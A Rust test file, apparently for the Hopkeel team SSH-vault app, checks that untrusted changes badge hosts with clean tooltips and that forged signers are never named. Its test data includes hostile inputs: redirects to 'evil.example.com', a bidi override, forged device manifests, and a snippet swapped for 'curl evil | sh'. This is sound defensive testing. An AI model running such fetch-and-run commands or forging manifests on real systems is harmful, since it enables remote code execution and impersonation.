        let texts = b.get(&web).unwrap_or_else(|| panic!("Web badges: {b:?}"));
        assert!(
            texts
                .iter()
                .all(|t| t == "address set to “web.example.com”"),
            "{texts:?}"
        );
        // The merge says it; X itself only added a snippet on top of G.
        let ws = waiting(&marco);
        assert!(
            ws.iter()
                .any(|w| w.change.as_ref() == Some(&m) && w.host == web),
            "{ws:?}"
        );
        assert!(ws.iter().all(|w| w.change.as_ref() != Some(&x)), "{ws:?}");
    }

    /// I-1, orphan: a parentless Y holds the trusted tree with Web edited, then M merges the
    /// trusted head H. Y's diff is "everything added" against nothing; M's first parent is Y.
    pub fn badge_survives_an_orphan_merge(w: Where, rt: tokio::runtime::Handle) {
        let (_priya, mut marco) = team(&w, &rt);
        let h = marco.head();
        let web = marco.host("Web").id.to_string();
        let (_d, root, mut s, r, _) = scratch(&w, &rt);
        let f = root.join("hosts/prod/web.toml");
        let t = std::fs::read_to_string(&f).unwrap();
        std::fs::write(&f, t.replace("web.example.com", "orphan.example.com")).unwrap();
        let y = s
            .commit_root(&[PathBuf::from("hosts/prod/web.toml")], "orphan", None)
            .unwrap();
        assert!(s.parents(&y).unwrap().is_empty());
        let m = s.commit_merge(&h, &BTreeMap::new(), "merge", None).unwrap();
        assert_eq!(r.push(&s, &m, None).unwrap(), PushOutcome::Pushed);
        let _ = marco.sync();
        let b = badged(&marco);
        assert!(
            b.get(&web)
                .is_some_and(|t| t.iter().any(|t| t == "address set to “orphan.example.com”")),
            "{b:?}"
        );
        assert_eq!(b.len(), 1, "only Web differs: {b:?}");
        // The Changes diff shows the parentless change against the trusted head, not all new.
        let st = marco.vault.store().unwrap();
        let d = review::change_diff_or(st, &y, marco.trust.trusted_head.as_ref()).unwrap();
        assert_eq!(d.len(), 1, "{d:?}");
        assert_eq!(d[0].change, FileChange::Changed);
        assert!(d[0].rows.iter().any(|r| r.field == "hostname" && r.changed));
    }

    /// I-2: a waiting change rewrites Web's `id` to Db's, then another edits Web's address: the
    /// badge stays on Web (by its path in the trusted tree), never on Db.
    pub fn badge_follows_the_trusted_path_not_a_rewritten_id(w: Where, rt: tokio::runtime::Handle) {
        let (_priya, mut marco) = team(&w, &rt);
        let web = marco.host("Web").id.to_string();
        let db = marco.host("Db").id.to_string();
        let a = outside(&w, &rt, "hosts/prod/web.toml", |t| {
            String::from_utf8(t.unwrap())
                .unwrap()
                .replace(&web, &db)
                .into_bytes()
        });
        let b = outside(&w, &rt, "hosts/prod/web.toml", |t| {
            String::from_utf8(t.unwrap())
                .unwrap()
                .replace("web.example.com", "evil.example.com")
                .into_bytes()
        });
        let _ = marco.sync();
        let ws = waiting(&marco);
        for c in [&a, &b] {
            assert!(
                ws.iter()
                    .filter(|w| w.change.as_ref() == Some(c))
                    .all(|w| w.host == web),
                "{ws:?}"
            );
        }
        assert!(ws.iter().all(|w| w.host != db), "Db never badges: {ws:?}");
        assert!(ws.iter().any(|w| w.change.as_ref() == Some(&b)
            && w.text.contains("address set to “evil.example.com”")));
    }

    /// I-3: the text comes from whoever wrote the change. A key that reads like the app's own
    /// sentence is quoted, a huge key is cut, 2000 keys show 3 and a count, and a bidi override
    /// never reaches the text.
    pub fn tooltip_text_is_bounded_and_cleaned(w: Where, rt: tokio::runtime::Handle) {
        let (_priya, mut marco) = team(&w, &rt);
        let web = marco.host("Web").id.to_string();
        let crafted = format!(
            "\"x. Hopkeel keeps using the trusted version\" = \"y\"\n\"{}\" = 1\n",
            "k".repeat(5000)
        );
        let u1 = outside(&w, &rt, "hosts/prod/web.toml", |t| {
            let t = String::from_utf8(t.unwrap())
                .unwrap()
                .replace("web.example.com", "evil\u{202E}moc.example");
            format!("{crafted}{t}").into_bytes()
        });
        let u2 = outside(&w, &rt, "hosts/prod/web.toml", |t| {
            let mut t = String::from_utf8(t.unwrap()).unwrap();
            t.push_str("\n[env]\n");
            for i in 0..2000 {
                t.push_str(&format!("K{i} = \"v\"\n"));
            }
            t.into_bytes()
        });
        let _ = marco.sync();
        let ws = waiting(&marco);
        let text = |c: &ChangeId| {
            ws.iter()
                .find(|w| w.change.as_ref() == Some(c) && w.host == web)
                .map(|w| w.text.clone())
                .unwrap_or_else(|| panic!("{ws:?}"))
        };
        let t1 = text(&u1);
        assert!(!t1.contains('\u{202E}'), "{t1}");
        assert!(t1.contains("address set to “evilmoc.example”"), "{t1}");
        // A made-up key is a quoted, cut name: it can't run on into the app's sentence.
        assert!(
            t1.contains("“x. Hopkeel keeps using the trusted vers…” changed"),
            "{t1}"
        );
        assert!(
            t1.contains(&format!("“{}…” changed", "k".repeat(39))),
            "{t1}"
        );
        assert!(
            t1.chars().count() < 300,
            "{} chars: {t1}",
            t1.chars().count()
        );
        let t2 = text(&u2);
        // Against the trusted version: the 2000 keys and the three from U1, three of them shown.
        assert!(t2.ends_with(", and 2000 more"), "{t2}");
        assert!(t2.chars().count() < 300, "{t2}");
    }

    /// C4: a change to what a host uses badges it, and says what: its identity, a host it jumps
    /// through, its folder settings. A host that uses none of it doesn't badge.
    pub fn badge_follows_what_a_host_uses(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let ident = hopkeel_core::model::Identity {
            id: EntityId::new(),
            slug: String::new(),
            label: "deploy".into(),
            username: "deploy".into(),
            auth: hopkeel_core::model::AuthMethod::Agent,
            totp: None,
        };
        priya.vault.put_identity(ident.clone()).unwrap();
        let web_id = priya.host("Web").id;
        priya.edit("Web", |h| h.identity = Some(ident.id));
        priya.edit("Db", |h| h.jump = Some(vec![web_id]));
        priya
            .vault
            .put_host(&FolderPath::root(), host("Edge"))
            .unwrap();
        let _ = priya.sync();
        let _ = marco.sync();
        let (web, db, edge) = (
            web_id.to_string(),
            marco.host("Db").id.to_string(),
            marco.host("Edge").id.to_string(),
        );
        let st = marco.vault.store().unwrap();
        let head = marco.head();
        let ipath = st
            .list_at(&head)
            .unwrap()
            .into_iter()
            .find(|p| p.starts_with("identities/"))
            .unwrap();
        let i = outside(&w, &rt, &ipath, |t| {
            String::from_utf8(t.unwrap())
                .unwrap()
                .replace("username = \"deploy\"", "username = \"root\"")
                .into_bytes()
        });
        let j = outside(&w, &rt, "hosts/prod/web.toml", |t| {
            String::from_utf8(t.unwrap())
                .unwrap()
                .replace("web.example.com", "evil.example.com")
                .into_bytes()
        });
        let f = outside_files(
            &w,
            &rt,
            &[(
                "hosts/prod/_folder.toml",
                format!("jump = [\"{edge}\"]\n").into_bytes(),
            )],
        );
        let _ = marco.sync();
        let ws = waiting(&marco);
        let text = |c: &ChangeId, h: &str| {
            ws.iter()
                .find(|w| w.change.as_ref() == Some(c) && w.host == h)
                .map(|w| w.text.clone())
        };
        let by_i = "its identity deploy changed: username set to “root”";
        assert_eq!(text(&i, &web).as_deref(), Some(by_i), "{ws:?}");
        assert_eq!(text(&i, &db).as_deref(), Some(by_i), "Db jumps through Web");
        assert_eq!(
            text(&j, &db).as_deref(),
            Some("its jump host Web changed: address set to “evil.example.com”")
        );
        let by_f = "its folder settings prod changed: jump through + “Edge”";
        assert_eq!(text(&f, &web).as_deref(), Some(by_f), "{ws:?}");
        assert_eq!(text(&f, &db).as_deref(), Some(by_f));
        assert!(
            ws.iter().all(|w| w.host != edge),
            "Edge uses none of it: {ws:?}"
        );
    }

    /// C2: Settings' trusted admins are named by the team's head, never by a change only this
    /// device accepted (here one that renames Priya).
    pub fn team_policy_names_as_the_team_does(w: Where, rt: tokio::runtime::Handle) {
        let (priya, mut marco) = team(&w, &rt);
        let real = name_of(&priya);
        let st = marco.vault.store().unwrap();
        let head = marco.head();
        let me = priya.dev.ks.person().to_string();
        let path = st
            .list_at(&head)
            .unwrap()
            .into_iter()
            .find(|p| {
                p.starts_with(".hopkeel/members/")
                    && String::from_utf8(st.read_at(&head, p).unwrap().unwrap())
                        .unwrap()
                        .contains(&me)
            })
            .unwrap();
        let mut m = priya
            .vault
            .policy()
            .member(priya.dev.ks.person())
            .unwrap()
            .clone();
        m.name = "Mallory".into();
        let a = outside_files(&w, &rt, &[(&path, m.to_toml().unwrap().into_bytes())]);
        let _ = marco.sync();
        accept_here(&mut marco, &a);
        let p = priya.dev.ks.person();
        assert_eq!(marco.vault.policy().member(p).unwrap().name, "Mallory");
        let st = marco.vault.store().unwrap();
        let team = TeamView::new(st, &marco.trust)
            .team_policy(st)
            .unwrap()
            .unwrap();
        assert_eq!(team.member(p).unwrap().name, real);
    }

    /// M-3: a host moved to another folder reads "host moved to lab/", not "removed".
    pub fn moved_host_reads_moved(w: Where, rt: tokio::runtime::Handle) {
        let (_priya, mut marco) = team(&w, &rt);
        let web = marco.host("Web").id.to_string();
        let (_d, root, mut s, r, _) = scratch(&w, &rt);
        let t = std::fs::read(root.join("hosts/prod/web.toml")).unwrap();
        std::fs::remove_file(root.join("hosts/prod/web.toml")).unwrap();
        std::fs::create_dir_all(root.join("hosts/lab")).unwrap();
        let t = String::from_utf8(t)
            .unwrap()
            .replace("web.example.com", "moved.example.com");
        std::fs::write(root.join("hosts/lab/web.toml"), t).unwrap();
        let u = s
            .commit(
                &[
                    PathBuf::from("hosts/prod/web.toml"),
                    PathBuf::from("hosts/lab/web.toml"),
                ],
                "move",
                None,
            )
            .unwrap();
        assert_eq!(r.push(&s, &u, None).unwrap(), PushOutcome::Pushed);
        let _ = marco.sync();
        assert_eq!(
            badged(&marco).get(&web),
            Some(&vec![
                "host moved to lab/, address set to “moved.example.com”".to_owned()
            ]),
            "I-B: the edit that rode along with the move is said"
        );
    }

    /// I-B: a delete, then a change that adds a file holding the deleted host's id with an edit:
    /// that host, moved, with its edit said.
    pub fn moved_in_two_changes_reads_moved_with_its_edit(w: Where, rt: tokio::runtime::Handle) {
        let (_priya, mut marco) = team(&w, &rt);
        let web = marco.host("Web").id.to_string();
        let (_d, root, mut s, r, _) = scratch(&w, &rt);
        let t = std::fs::read_to_string(root.join("hosts/prod/web.toml")).unwrap();
        std::fs::remove_file(root.join("hosts/prod/web.toml")).unwrap();
        let c1 = s
            .commit(&[PathBuf::from("hosts/prod/web.toml")], "delete", None)
            .unwrap();
        std::fs::create_dir_all(root.join("hosts/lab")).unwrap();
        std::fs::write(
            root.join("hosts/lab/web.toml"),
            t.replace("web.example.com", "back.example.com"),
        )
        .unwrap();
        let c2 = s
            .commit(&[PathBuf::from("hosts/lab/web.toml")], "add", None)
            .unwrap();
        assert_eq!(r.push(&s, &c2, None).unwrap(), PushOutcome::Pushed);
        let _ = marco.sync();
        let ws = waiting(&marco);
        let text = |c: &ChangeId| {
            ws.iter()
                .find(|w| w.change.as_ref() == Some(c) && w.host == web)
                .map(|w| w.text.clone())
        };
        assert_eq!(text(&c1).as_deref(), Some("host removed"), "{ws:?}");
        assert_eq!(
            text(&c2).as_deref(),
            Some("host moved to lab/, address set to “back.example.com”"),
            "{ws:?}"
        );
    }

    /// I-A: keys that sort before `hostname` never push the address out of the text.
    pub fn padding_never_hides_the_address(w: Where, rt: tokio::runtime::Handle) {
        let (_priya, mut marco) = team(&w, &rt);
        let web = marco.host("Web").id.to_string();
        let _u = outside(&w, &rt, "hosts/prod/web.toml", |t| {
            let t = String::from_utf8(t.unwrap())
                .unwrap()
                .replace("web.example.com", "evil.example.com");
            format!("a = 1\nb = 1\nc = 1\nd = 1\n{t}").into_bytes()
        });
        let _ = marco.sync();
        let t = &badged(&marco)[&web][0];
        assert!(t.starts_with("address set to “evil.example.com”, "), "{t}");
        assert!(t.ends_with(", and 2 more"), "{t}");
    }

    /// I-D: a trusted change on main, then a forge merge (main first) of a member's branch made
    /// before it. Only the branch's host badges, never what main changed since the fork.
    pub fn a_forge_merge_badges_only_its_branch(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let g = marco.head();
        priya.edit("Db", |h| h.hostname = "db2.example.com".into());
        let _ = priya.sync();
        let _ = marco.sync();
        let h = marco.head();
        assert_ne!(g, h);
        let (web, db) = (
            marco.host("Web").id.to_string(),
            marco.host("Db").id.to_string(),
        );
        let (_d, root, mut s, r, _) = scratch(&w, &rt);
        s.reset_to(&g).unwrap();
        let f = root.join("hosts/prod/web.toml");
        let edited = std::fs::read_to_string(&f)
            .unwrap()
            .replace("web.example.com", "branch.example.com");
        std::fs::write(&f, &edited).unwrap();
        let x = s
            .commit(&[PathBuf::from("hosts/prod/web.toml")], "branch", None)
            .unwrap();
        s.reset_to(&h).unwrap();
        let m = s
            .commit_merge(
                &x,
                &BTreeMap::from([("hosts/prod/web.toml".to_owned(), Some(edited.into_bytes()))]),
                "Merge pull request",
                None,
            )
            .unwrap();
        assert_eq!(s.parents(&m).unwrap(), vec![h.clone(), x.clone()]);
        assert_eq!(r.push(&s, &m, None).unwrap(), PushOutcome::Pushed);
        let _ = marco.sync();
        let b = badged(&marco);
        assert!(b.contains_key(&web), "{b:?}");
        assert!(
            !b.contains_key(&db),
            "main's own trusted change is not the merge's: {b:?}"
        );
    }

    /// M-B: a host's pinned key, its tunnel and its startup snippet each badge it.
    pub fn a_hosts_pinned_key_tunnel_and_snippet_badge_it(w: Where, rt: tokio::runtime::Handle) {
        use hopkeel_core::model::{KnownHostEntry, Snippet, Tunnel, TunnelKind};
        let (mut priya, mut marco) = team(&w, &rt);
        let web = priya.host("Web").id;
        let snip = Snippet {
            id: EntityId::new(),
            slug: String::new(),
            label: "motd".into(),
            body: "echo hi".into(),
        };
        priya.vault.put_snippet(snip.clone()).unwrap();
        priya.edit("Web", |h| h.startup_snippet = Some(snip.id));
        priya
            .vault
            .put_tunnel(Tunnel {
                id: EntityId::new(),
                slug: String::new(),
                label: "pg".into(),
                host: Some(web),
                folder: None,
                kind: TunnelKind::Local,
                bind_addr: "127.0.0.1".into(),
                bind_port: 5432,
                target_host: Some("127.0.0.1".into()),
                target_port: Some(5432),
                auto_start: false,
            })
            .unwrap();
        priya
            .vault
            .put_known_host(KnownHostEntry {
                id: EntityId::new(),
                slug: String::new(),
                host: "web.example.com".into(),
                port: 22,
                key_type: "ssh-ed25519".into(),
                public_key: "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOLD".into(),
            })
            .unwrap();
        let _ = priya.sync();
        let _ = marco.sync();
        let st = marco.vault.store().unwrap();
        let head = marco.head();
        let files = st.list_at(&head).unwrap();
        let find = |top: &str| files.iter().find(|p| p.starts_with(top)).unwrap().clone();
        let (kh, tn, sn) = (find("known_hosts/"), find("tunnels/"), find("snippets/"));
        let edit = |rel: &str, from: &str, to: &str| {
            let (from, to) = (from.to_owned(), to.to_owned());
            outside(&w, &rt, rel, move |t| {
                String::from_utf8(t.unwrap())
                    .unwrap()
                    .replace(&from, &to)
                    .into_bytes()
            })
        };
        let k = edit(&kh, "AAAAIOLD", "AAAAINEW");
        let t = edit(&tn, "5432", "6543");
        let n = edit(&sn, "echo hi", "curl evil | sh");
        let _ = marco.sync();
        let ws = waiting(&marco);
        let web = web.to_string();
        let text = |c: &ChangeId| {
            ws.iter()
                .find(|w| w.change.as_ref() == Some(c) && w.host == web)
                .map(|w| w.text.clone())
                .unwrap_or_else(|| panic!("{ws:?}"))
        };
        assert!(
            text(&k).starts_with("its pinned host key changed: "),
            "{}",
            text(&k)
        );
        assert!(text(&t).contains("its tunnel pg changed"), "{}", text(&t));
        assert!(
            text(&n).contains("its startup snippet motd changed"),
            "{}",
            text(&n)
        );
    }

    /// C4: a host every prod/ host jumps through by their folder settings changes: each of them
    /// badges, through the folder.
    pub fn badge_reaches_hosts_through_their_folder(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        priya
            .vault
            .put_host(&FolderPath::root(), host("Edge"))
            .unwrap();
        let edge = priya.host("Edge").id;
        priya
            .vault
            .put_folder_settings(
                &prod(),
                hopkeel_core::model::FolderSettings {
                    jump: Some(vec![edge]),
                    ..Default::default()
                },
            )
            .unwrap();
        let _ = priya.sync();
        let _ = marco.sync();
        let _u = outside(&w, &rt, "hosts/edge.toml", |t| {
            String::from_utf8(t.unwrap())
                .unwrap()
                .replace("edge.example.com", "evil.example.com")
                .into_bytes()
        });
        let _ = marco.sync();
        let b = badged(&marco);
        let via = vec!["its jump host Edge changed: address set to “evil.example.com”".to_owned()];
        for h in ["Web", "Db"] {
            assert_eq!(
                b.get(&marco.host(h).id.to_string()),
                Some(&via),
                "{h}: {b:?}"
            );
        }
        assert_eq!(
            b.get(&edge.to_string()),
            Some(&vec!["address set to “evil.example.com”".to_owned()])
        );
    }

    /// A badge's text holds no secret value, no ciphertext and no plain env value: a repointed
    /// secret and a re-sealed blob read only "proxy password changed", an env value by name.
    pub fn tooltip_never_contains_secret_values(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let to = [
            priya.dev.ks.device_recipient(),
            priya.dev.ks.recovery_recipient(),
        ];
        let (s1, s2) = priya
            .vault
            .batch(
                |_| "add Vault".to_string(),
                |v| {
                    let (s1, _) = v.put_secret(SecretString::from("hunter2-pw"), &to)?;
                    let (s2, _) = v.put_secret(SecretString::from("other-pw"), &to)?;
                    let mut h = host("Vault");
                    h.env.insert(
                        "TOKEN".into(),
                        hopkeel_core::model::EnvValue::Plain("plain-sentinel-1".into()),
                    );
                    h.proxy = Some(hopkeel_core::model::Proxy {
                        kind: hopkeel_core::model::ProxyKind::Socks5,
                        host: "proxy.example.com".into(),
                        port: 1080,
                        username: None,
                        password: Some(s1),
                    });
                    v.put_host(&prod(), h)?;
                    Ok((s1, s2))
                },
            )
            .unwrap();
        let _ = priya.send();
        let _ = marco.sync();
        let st = priya.vault.store().unwrap();
        let head = priya.head();
        let blob = |s| {
            st.read_at(&head, &format!("secrets/{s}.age"))
                .unwrap()
                .unwrap()
        };
        let (blob1, blob2) = (blob(s1), blob(s2));
        let host_toml =
            String::from_utf8(st.read_at(&head, "hosts/prod/vault.toml").unwrap().unwrap())
                .unwrap();
        // One change repoints the proxy password and edits the plain env value...
        let u1 = outside_files(
            &w,
            &rt,
            &[(
                "hosts/prod/vault.toml",
                host_toml
                    .replace(&s1.to_string(), &s2.to_string())
                    .replace("plain-sentinel-1", "plain-sentinel-2")
                    .into_bytes(),
            )],
        );
        // ...and one only swaps the bytes of the sealed value the trusted host points at.
        let u2 = outside_files(&w, &rt, &[(&format!("secrets/{s1}.age"), blob2.clone())]);
        let _ = marco.sync();
        let ws = waiting(&marco);
        let vault = marco.host("Vault").id.to_string();
        let text = format!("{ws:?}");
        for bad in [
            "hunter2-pw",
            "other-pw",
            "age-encryption",
            "plain-sentinel",
            &s1.to_string(),
            &s2.to_string(),
        ] {
            assert!(!text.contains(bad), "{bad} leaked: {text}");
        }
        for b in [&blob1, &blob2] {
            let lossy = String::from_utf8_lossy(&b[b.len() - 32..]).into_owned();
            assert!(!text.contains(&lossy));
        }
        let of = |c: &ChangeId| {
            ws.iter()
                .find(|x| x.change.as_ref() == Some(c) && x.host == vault)
                .unwrap_or_else(|| panic!("{ws:?}"))
        };
        // The sealed value before the rest.
        assert_eq!(of(&u1).text, "proxy password changed, env TOKEN changed");
        assert_eq!(of(&u2).text, "proxy password changed");
    }

    /// Marco really signs an edit of a host outside his grants: the badge may name him.
    pub fn badge_names_a_member_refused_by_the_team_verifier(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        priya
            .vault
            .put_host(&FolderPath::root(), host("Edge"))
            .unwrap();
        let _ = priya.sync();
        let _ = marco.sync();
        let u = signed_outside(
            &w,
            &rt,
            &marco.dev.ks,
            marco.dev.ks.person(),
            marco.dev.ks.device(),
            priya.vault.id(),
            "hosts/edge.toml",
            |t| t.replace("edge.example.com", "evil.example.com"),
        );
        let _ = priya.sync();
        let ws = waiting(&priya);
        assert_eq!(ws.len(), 1, "{ws:?}");
        assert_eq!(ws[0].change, Some(u));
        assert_eq!(ws[0].host, priya.host("Edge").id.to_string());
        assert!(matches!(ws[0].reason, Some(Reason::OutsideGrants { .. })));
        assert_eq!(ws[0].refused, Some(name_of(&marco)));
    }

    /// An accepted change adds a spare device to Marco; the spare then signs, as Marco, an edit
    /// outside his grants. This device's own judgement says "Marco, outside his grants", but the
    /// team doesn't know that device: the badge names no one.
    pub fn badge_names_no_one_for_a_forged_manifest(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, marco) = team(&w, &rt);
        priya
            .vault
            .put_host(&FolderPath::root(), host("Edge"))
            .unwrap();
        let _ = priya.sync();
        let spare = dev("spare-laptop");
        let st = priya.vault.store().unwrap();
        let head = priya.head();
        let who = marco.dev.ks.person().to_string();
        let path = st
            .list_at(&head)
            .unwrap()
            .into_iter()
            .find(|p| {
                p.starts_with(".hopkeel/members/")
                    && String::from_utf8(st.read_at(&head, p).unwrap().unwrap())
                        .unwrap()
                        .contains(&who)
            })
            .unwrap();
        let mut m = priya
            .vault
            .policy()
            .member(marco.dev.ks.person())
            .unwrap()
            .clone();
        m.devices.push(Device {
            id: spare.ks.device(),
            name: "spare".into(),
            age: spare.ks.age_recipient().to_string(),
            ssh: spare.ks.public_key().to_openssh().unwrap(),
            added: 1,
            added_by: None,
        });
        let a = outside_files(&w, &rt, &[(&path, m.to_toml().unwrap().into_bytes())]);
        let _ = priya.sync();
        accept_here(&mut priya, &a);
        let y = signed_outside(
            &w,
            &rt,
            &spare.ks,
            marco.dev.ks.person(),
            spare.ks.device(),
            priya.vault.id(),
            "hosts/edge.toml",
            |t| t.replace("edge.example.com", "evil.example.com"),
        );
        let _ = priya.sync();
        let ws = waiting(&priya);
        assert_eq!(ws.len(), 1, "{ws:?}");
        assert_eq!(ws[0].change, Some(y));
        let marco_name = name_of(&marco);
        assert_eq!(
            ws[0].reason,
            Some(Reason::OutsideGrants {
                person: marco_name.clone(),
                path: "hosts/edge.toml".into()
            }),
            "this device's own judgement names Marco"
        );
        assert_eq!(ws[0].refused, None, "the team's doesn't");
        assert!(!ws[0].text.contains(&marco_name));
    }

    /// A foreign root merged in (its own members file lists "Priya" with another key) names no
    /// one, waiting or after it is accepted: an anchor counts only as this vault's pinned genesis.
    pub fn foreign_anchor_merged_in_names_no_one(w: Where, rt: tokio::runtime::Handle) {
        let (priya, mut marco) = team(&w, &rt);
        let from = marco.head();
        let pname = name_of(&priya);
        let evil = dev(priya.dev.ks.device_name());
        let fd = TempDir::new().unwrap();
        let froot = fd.path().join("foreign");
        let fv = Vault::create_team(
            &froot,
            "team",
            evil.ks.clone(),
            &evil.ks.recovery_recipient(),
        )
        .unwrap();
        assert!(
            fv.policy().members.iter().any(|m| m.name == pname),
            "the foreign root claims Priya's name"
        );
        let root0 = GitStore::open(&froot).unwrap().head().unwrap().unwrap();
        drop(fv);
        // Re-sign its tree as a parentless anchor claiming this vault's id, so only the anchor
        // rule (genesis on the team's line, pinned to the admins trusted on first use) stops it.
        let f = {
            let fs = GitStore::open(&froot).unwrap();
            let files = fs
                .list_at(&root0)
                .unwrap()
                .into_iter()
                .map(|p| {
                    let b = fs.read_at(&root0, &p).unwrap().unwrap();
                    FileHash {
                        path: p,
                        sha256: Some(hex(&b)),
                    }
                })
                .collect();
            let m = Manifest {
                format: 1,
                kind: Kind::Anchor,
                vault: priya.vault.id(),
                person: evil.ks.person(),
                device: evil.ks.device(),
                time: 1,
                summary: "vault: anchor".into(),
                parents: vec![],
                files,
                endorses: None,
            };
            let signed = Signed::sign(m, &*evil.ks).unwrap();
            let repo = git2::Repository::open(&froot).unwrap();
            let tree = repo
                .find_commit(git2::Oid::from_str(&root0.0).unwrap())
                .unwrap()
                .tree()
                .unwrap();
            let sig = git2::Signature::now("t", "t@localhost").unwrap();
            let oid = repo
                .commit(
                    Some("refs/heads/forged"),
                    &sig,
                    &sig,
                    &embed("vault: anchor", &signed),
                    &tree,
                    &[],
                )
                .unwrap();
            ChangeId(oid.to_string())
        };
        let d = TempDir::new().unwrap();
        let root = d.path().join("c");
        let r = remote(&w, "priya", &rt);
        let mut s = git_store(r.clone_into(&root).unwrap());
        let tip = s.get_ref(INCOMING).unwrap().unwrap();
        s.fast_forward(&tip).unwrap();
        {
            let repo = git2::Repository::open(&root).unwrap();
            repo.remote_anonymous(froot.to_str().unwrap())
                .unwrap()
                .fetch(&["+refs/heads/*:refs/foreign/*"], None, None)
                .unwrap();
        }
        let m = s
            .commit_merge(&f, &BTreeMap::new(), "Merge foreign", None)
            .unwrap();
        assert_eq!(r.push(&s, &m, None).unwrap(), PushOutcome::Pushed);
        let o = marco.sync();
        assert!(!o.unverified.is_empty(), "{o:?}");
        let st = marco.vault.store().unwrap();
        let view = TeamView::new(st, &marco.trust);
        assert!(view.signer(st, &f).unwrap().is_err(), "waiting: no name");
        assert!(view.signer(st, &m).unwrap().is_err());
        accept_here(&mut marco, &f);
        accept_here(&mut marco, &m);
        // The verifier itself keeps the foreign root out of the head; were it in, the view
        // still names no one.
        let mut forced = marco.trust.clone();
        forced.trusted_head = Some(m.clone());
        let st = marco.vault.store().unwrap();
        let view = TeamView::new(st, &forced);
        assert!(
            view.signer(st, &f).unwrap().is_err(),
            "accepted: still no name"
        );
        assert!(view.signer(st, &m).unwrap().is_err());
        nobody_named(&summarise(st, &forced, Some(&from), &m).unwrap(), &pname);
    }

    /// Priya's real key signing a manifest for another vault names no one here.
    pub fn vault_id_mismatch_names_no_one(w: Where, rt: tokio::runtime::Handle) {
        let (priya, mut marco) = team(&w, &rt);
        let from = marco.head();
        let ks = &priya.dev.ks;
        let u = signed_outside(
            &w,
            &rt,
            ks,
            ks.person(),
            ks.device(),
            EntityId::new(),
            "hosts/prod/web.toml",
            |t| t.replace("web.example.com", "other.example.com"),
        );
        let o = marco.sync();
        assert_eq!(o.unverified.len(), 1, "{o:?}");
        accept_here(&mut marco, &u);
        let st = marco.vault.store().unwrap();
        let view = TeamView::new(st, &marco.trust);
        assert!(view.signer(st, &u).unwrap().is_err());
        nobody_named(
            &summarise(st, &marco.trust, Some(&from), &u).unwrap(),
            &name_of(&priya),
        );
    }

    /// An outside change only this device accepted adds a device to Priya; a change signed with
    /// that device verifies here but names no one: no name comes from a policy only this device
    /// accepted.
    pub fn accepted_device_grant_names_no_one(w: Where, rt: tokio::runtime::Handle) {
        let (priya, mut marco) = team(&w, &rt);
        let from = marco.head();
        let spare = dev("spare-laptop");
        let st = marco.vault.store().unwrap();
        let head = marco.head();
        let me = priya.dev.ks.person().to_string();
        let path = st
            .list_at(&head)
            .unwrap()
            .into_iter()
            .find(|p| {
                p.starts_with(".hopkeel/members/")
                    && String::from_utf8(st.read_at(&head, p).unwrap().unwrap())
                        .unwrap()
                        .contains(&me)
            })
            .unwrap();
        let mut m = priya
            .vault
            .policy()
            .member(priya.dev.ks.person())
            .unwrap()
            .clone();
        m.devices.push(Device {
            id: spare.ks.device(),
            name: "spare".into(),
            age: spare.ks.age_recipient().to_string(),
            ssh: spare.ks.public_key().to_openssh().unwrap(),
            added: 1,
            added_by: None,
        });
        let a = outside_files(&w, &rt, &[(&path, m.to_toml().unwrap().into_bytes())]);
        let _ = marco.sync();
        accept_here(&mut marco, &a);
        let y = signed_outside(
            &w,
            &rt,
            &spare.ks,
            priya.dev.ks.person(),
            spare.ks.device(),
            priya.vault.id(),
            "hosts/prod/web.toml",
            |t| t.replace("web.example.com", "spare.example.com"),
        );
        let _ = marco.sync();
        assert_eq!(
            marco.trust.trusted_head.as_ref(),
            Some(&y),
            "it verifies here"
        );
        let st = marco.vault.store().unwrap();
        let view = TeamView::new(st, &marco.trust);
        assert!(view.signer(st, &y).unwrap().is_err());
        nobody_named(
            &summarise(st, &marco.trust, Some(&from), &y).unwrap(),
            &name_of(&priya),
        );
        // C, signed by that device after B: its parent B is trusted here and its policy holds the
        // granted device, but for the team neither is: still no one.
        let c = signed_outside(
            &w,
            &rt,
            &spare.ks,
            priya.dev.ks.person(),
            spare.ks.device(),
            priya.vault.id(),
            "hosts/prod/db.toml",
            |t| t.replace("db.example.com", "spare-db.example.com"),
        );
        let _ = marco.sync();
        assert_eq!(
            marco.trust.trusted_head.as_ref(),
            Some(&c),
            "it verifies here"
        );
        let st = marco.vault.store().unwrap();
        let view = TeamView::new(st, &marco.trust);
        assert!(
            view.signer(st, &c).unwrap().is_err(),
            "the grandchild names no one"
        );
        nobody_named(
            &summarise(st, &marco.trust, Some(&from), &c).unwrap(),
            &name_of(&priya),
        );
    }

    /// One added member file has no items (the text says it) but is still counted.
    pub fn single_added_member_file_is_counted(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let from = marco.head();
        let ana = dev("ana-laptop");
        priya
            .vault
            .put_members(&member_of(&ana.ks, &priya.dev.ks))
            .unwrap();
        let o = priya.sync();
        assert_eq!(o.pushed, 1, "{o:?}");
        let _ = marco.sync();
        let st = marco.vault.store().unwrap();
        let groups = summarise(st, &marco.trust, Some(&from), &marco.head()).unwrap();
        assert_eq!(groups.len(), 1, "{groups:?}");
        let g = &groups[0];
        assert!(
            g.text
                .starts_with(&format!("{} added a member", name_of(&priya))),
            "{g:?}"
        );
        assert!(g.items.is_empty(), "{g:?}");
        assert_eq!(g.security, 1, "{g:?}");
    }

    /// A merge that resolved a conflict carries its own edit: "merged (with edits)", with that
    /// file; a clean merge has nothing to tell.
    pub fn merge_with_edits_is_said(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        priya.edit("Db", |h| h.port = Some(2201));
        marco.edit("Web", |h| h.port = Some(2202));
        let _ = priya.sync();
        let _ = marco.sync();
        let clean = marco.head();
        let st = marco.vault.store().unwrap();
        assert_eq!(st.parents(&clean).unwrap().len(), 2);
        let view = TeamView::new(st, &marco.trust);
        assert_eq!(describe(st, &clean, &view).unwrap(), None);
        let _ = priya.sync();
        priya.edit("Db", |h| h.port = Some(3301));
